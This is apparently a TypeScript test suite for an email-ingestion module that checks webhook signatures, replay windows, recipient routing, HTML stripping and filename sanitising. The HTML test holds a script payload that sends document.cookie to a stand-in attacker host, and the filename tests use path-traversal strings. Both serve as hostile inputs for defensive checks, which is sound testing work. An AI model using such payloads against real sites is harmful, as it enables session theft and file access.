import { test } from "node:test";
import assert from "node:assert/strict";
import { createHmac } from "node:crypto";
import {
  htmlToText,
  InboundRejected,
  isParseable,
  normaliseMailgun,
  normalisePostmark,
  sanitiseFilename,
  SIGNATURE_WINDOW_SECONDS,
  stripForwardPreamble,
  verifyMailgunSignature,
  verifySignature,
} from "../src/ingest/email.ts";

const SECRET = "test-secret-that-is-long-enough-to-be-real";

function sign(rawBody: string, timestamp: string, secret = SECRET): string {
  return createHmac("sha256", secret).update(`${timestamp}.${rawBody}`).digest("hex");
}

// ---------------------------------------------------------------- signatures

test("a correctly signed request is accepted", () => {
  const body = '{"To":"abc@in.treyn.app"}';
  const ts = String(Math.floor(Date.now() / 1000));
  assert.doesNotThrow(() =>
    verifySignature({ rawBody: body, signature: sign(body, ts), timestamp: ts, secret: SECRET }),
  );
});

test("a tampered body is rejected", () => {
  const ts = String(Math.floor(Date.now() / 1000));
  const signature = sign('{"To":"victim@in.treyn.app"}', ts);
  assert.throws(
    () =>
      verifySignature({
        rawBody: '{"To":"attacker@in.treyn.app"}',
        signature,
        timestamp: ts,
        secret: SECRET,
      }),
    (e: InboundRejected) => e.code === "bad_signature",
  );
});

test("a signature made with another secret is rejected", () => {
  const body = "{}";
  const ts = String(Math.floor(Date.now() / 1000));
  assert.throws(
    () =>
      verifySignature({
        rawBody: body,
        signature: sign(body, ts, "some-other-secret-entirely-different"),
        timestamp: ts,
        secret: SECRET,
      }),
    (e: InboundRejected) => e.code === "bad_signature",
  );
});

test("a captured request cannot be replayed later", () => {
  // The timestamp is part of what gets signed, so an attacker cannot refresh it.
  const body = "{}";
  const old = String(Math.floor(Date.now() / 1000) - SIGNATURE_WINDOW_SECONDS - 60);
  assert.throws(
    () => verifySignature({ rawBody: body, signature: sign(body, old), timestamp: old, secret: SECRET }),
    (e: InboundRejected) => e.code === "stale_request",
  );
});

test("a timestamp from the future is rejected too", () => {
  const body = "{}";
  const ahead = String(Math.floor(Date.now() / 1000) + SIGNATURE_WINDOW_SECONDS + 60);
  assert.throws(
    () => verifySignature({ rawBody: body, signature: sign(body, ahead), timestamp: ahead, secret: SECRET }),
    (e: InboundRejected) => e.code === "stale_request",
  );
});

test("a signature of the wrong length does not crash the comparison", () => {
  // timingSafeEqual throws on mismatched lengths; that throw would itself leak the length.
  const body = "{}";
  const ts = String(Math.floor(Date.now() / 1000));
  assert.throws(
    () => verifySignature({ rawBody: body, signature: "short", timestamp: ts, secret: SECRET }),
    (e: InboundRejected) => e.code === "bad_signature",
  );
});

test("a non-numeric timestamp is rejected", () => {
  assert.throws(
    () => verifySignature({ rawBody: "{}", signature: "x", timestamp: "not-a-time", secret: SECRET }),
    (e: InboundRejected) => e.code === "bad_timestamp",
  );
});

// ---------------------------------------------------------------- normalisation

test("the envelope recipient wins over the To header", () => {
  // `To` is written by the sender. Trusting it would let anyone aim a message at any
  // user's archive; only the address it was actually delivered to identifies the account.
  const message = normalisePostmark({
    OriginalRecipient: "real-user@in.treyn.app",
    To: "victim@in.treyn.app",
    TextBody: "Booking confirmed",
  });
  assert.equal(message.recipient, "real-user@in.treyn.app");
});

test("the recipient is lowercased so address casing cannot split an account", () => {
  const message = normalisePostmark({ OriginalRecipient: "AbC@In.Treyn.App", TextBody: "x" });
  assert.equal(message.recipient, "abc@in.treyn.app");
});

test("a message with no recipient is rejected", () => {
  assert.throws(
    () => normalisePostmark({ TextBody: "hello" }),
    (e: InboundRejected) => e.code === "no_recipient",
  );
});

test("a message with no body and no attachments is rejected", () => {
  assert.throws(
    () => normalisePostmark({ OriginalRecipient: "a@in.treyn.app", TextBody: "   " }),
    (e: InboundRejected) => e.code === "empty_message",
  );
});

test("an HTML-only message falls back to extracted text", () => {
  const message = normalisePostmark({
    OriginalRecipient: "a@in.treyn.app",
    HtmlBody: "<p>Departs <b>08:23</b></p>",
  });
  assert.match(message.text, /Departs/);
  assert.match(message.text, /08:23/);
});

test("the From header is kept but never used to route the message", () => {
  const message = normalisePostmark({
    OriginalRecipient: "a@in.treyn.app",
    From: "totally-not-forged@bank.example",
    TextBody: "x",
  });
  assert.equal(message.sender, "totally-not-forged@bank.example");
  assert.equal(message.recipient, "a@in.treyn.app", "routing comes from the envelope only");
});

// ---------------------------------------------------------------- html

test("scripts and styles are removed with their contents", () => {
  const text = htmlToText(
    `<style>.a{color:red}</style><script>fetch('https://evil.example/'+document.cookie)</script><p>Milan to Zurich</p>`,
  );
  assert.match(text, /Milan to Zurich/);
  assert.ok(!text.includes("evil.example"), "script contents must not reach the parser");
  assert.ok(!text.includes("color:red"));
});

test("block elements become line breaks so the parser sees structure", () => {
  const text = htmlToText("<div>Departs 08:23</div><div>Arrives 11:40</div>");
  assert.match(text, /Departs 08:23\n/);
});

test("entities are decoded", () => {
  assert.equal(htmlToText("<p>Z&uuml;rich &amp; Milan</p>").includes("&amp;"), false);
  assert.match(htmlToText("<p>A &lt;b&gt; tag</p>"), /A <b> tag/);
});

// ---------------------------------------------------------------- forwarding

test("a forwarding note on top is stripped", () => {
  const text = stripForwardPreamble(
    `hey here's the hotel one\n\n---------- Forwarded message ----------\nFrom: hotel@example.com\nCheck-in: 3 November 2026`,
  );
  assert.ok(!text.includes("hey here's the hotel one"));
  assert.match(text, /Check-in/);
});

test("Turkish and German forward markers are recognised", () => {
  assert.match(
    stripForwardPreamble("bak bunu ekle\n\n--------- İletilen ileti ---------\nRezervasyon: 8KQ2ZP"),
    /Rezervasyon/,
  );
  assert.match(
    stripForwardPreamble("siehe unten\n\n-------- Weitergeleitete Nachricht --------\nBuchung: 8KQ2ZP"),
    /Buchung/,
  );
});

test("a message with no forward marker is left alone", () => {
  const original = "Booking reference: 8KQ2ZP\nDeparts 08:23";
  assert.equal(stripForwardPreamble(original), original);
});

// ---------------------------------------------------------------- filenames

test("a filename cannot escape into a path", () => {
  assert.equal(sanitiseFilename("../../../etc/passwd"), "passwd");
  assert.equal(sanitiseFilename("..\\..\\windows\\system32\\config"), "config");
  assert.ok(!sanitiseFilename("...hidden").startsWith("."));
});

test("an empty or hostile filename still yields something usable", () => {
  assert.equal(sanitiseFilename(""), "attachment");
  assert.equal(sanitiseFilename("///"), "attachment");
  assert.equal(sanitiseFilename("....."), "attachment");
});

test("an ordinary filename survives intact", () => {
  assert.equal(sanitiseFilename("booking-EC314.pdf"), "booking-EC314.pdf");
});

test("only types we can actually read are sent for parsing", () => {
  assert.ok(isParseable("application/pdf"));
  assert.ok(isParseable("application/pdf; charset=binary"));
  assert.ok(isParseable("IMAGE/PNG"));
  assert.ok(!isParseable("application/zip"));
  assert.ok(!isParseable("application/x-msdownload"));
});


// ---------------------------------------------------------------- Mailgun

const MG_KEY = "mailgun-signing-key-for-tests-only";

function mailgunSig(timestamp: string, token: string, key = MG_KEY): string {
  return createHmac("sha256", key).update(`${timestamp}${token}`).digest("hex");
}

function freshMailgun(now = new Date()) {
  const timestamp = String(Math.floor(now.getTime() / 1000));
  const token = "a".repeat(50);
  return { timestamp, token, signature: mailgunSig(timestamp, token), signingKey: MG_KEY, now };
}

test("a genuine Mailgun signature passes", () => {
  assert.doesNotThrow(() => verifyMailgunSignature(freshMailgun()));
});

test("Mailgun signs timestamp and token, so changing either breaks it", () => {
  const base = freshMailgun();
  assert.throws(
    () => verifyMailgunSignature({ ...base, token: "b".repeat(50) }),
    (e: InboundRejected) => e.code === "bad_signature",
  );
  assert.throws(
    () => verifyMailgunSignature({ ...base, timestamp: String(Number(base.timestamp) - 1) }),
    (e: InboundRejected) => e.code === "bad_signature",
  );
});

test("a signature from someone else's key is refused", () => {
  const base = freshMailgun();
  assert.throws(
    () => verifyMailgunSignature({ ...base, signature: mailgunSig(base.timestamp, base.token, "wrong-key") }),
    (e: InboundRejected) => e.code === "bad_signature",
  );
});

test("a Mailgun request older than the window is refused", () => {
  const now = new Date("2026-09-21T12:00:00Z");
  const old = new Date(now.getTime() - (SIGNATURE_WINDOW_SECONDS + 5) * 1000);
  const base = freshMailgun(old);
  assert.throws(
    () => verifyMailgunSignature({ ...base, now }),
    (e: InboundRejected) => e.code === "stale_request",
  );
});

test("incomplete Mailgun signature fields are refused before any HMAC work", () => {
  const base = freshMailgun();
  for (const missing of ["timestamp", "token", "signature"] as const) {
    assert.throws(
      () => verifyMailgunSignature({ ...base, [missing]: "" }),
      (e: InboundRejected) => e.code === "missing_signature",
      `${missing} was not required`,
    );
  }
});

test("Mailgun identifies the user by the envelope recipient only", () => {
  // The To: header is written by whoever sent the mail, so it must not be a fallback here.
  const message = normaliseMailgun({
    recipient: "  A7F3K2Q9@in.treyn.app ",
    from: "someone@example.com",
    bodyPlain: "Booking confirmed",
  });
  assert.equal(message.recipient, "a7f3k2q9@in.treyn.app");

  assert.throws(
    () => normaliseMailgun({ from: "x@y.z", subject: "To: victim@in.treyn.app", bodyPlain: "hi" }),
    (e: InboundRejected) => e.code === "no_recipient",
  );
});

test("the full body wins over Mailgun's stripped version", () => {
  // A forwarded booking keeps its details inside the quoted section that stripping removes.
  const message = normaliseMailgun({
    recipient: "a@in.treyn.app",
    strippedText: "FYI",
    bodyPlain: "FYI\n\n> Flight TK1827 09:15 IST to CDG",
  });
  assert.match(message.text, /TK1827/);
});

test("an HTML-only Mailgun message is reduced to text", () => {
  const message = normaliseMailgun({
    recipient: "a@in.treyn.app",
    bodyHtml: "<p>Flight <b>TK1827</b></p><script>alert(1)</script>",
  });
  assert.match(message.text, /TK1827/);
  assert.doesNotMatch(message.text, /alert/);
});

test("a Mailgun message with neither body nor attachment is refused", () => {
  assert.throws(
    () => normaliseMailgun({ recipient: "a@in.treyn.app", bodyPlain: "   " }),
    (e: InboundRejected) => e.code === "empty_message",
  );
});

test("an attachment alone is enough to accept a Mailgun message", () => {
  const message = normaliseMailgun({
    recipient: "a@in.treyn.app",
    attachments: [{ name: "ticket.pdf", contentType: "application/pdf", content: "JVBER", byteSize: 5 }],
  });
  assert.equal(message.attachments.length, 1);
  assert.equal(message.text, "");
});

test("Mailgun authentication results are read, and junk headers do not fail the message", () => {
  const good = normaliseMailgun({
    recipient: "a@in.treyn.app",
    bodyPlain: "x",
    messageHeaders: JSON.stringify([["Authentication-Results", "spf=pass"], ["Subject", "x"]]),
  });
  assert.equal(good.authResults, "spf=pass");

  const junk = normaliseMailgun({
    recipient: "a@in.treyn.app",
    bodyPlain: "x",
    messageHeaders: "not json at all",
  });
  assert.equal(junk.authResults, null);
});
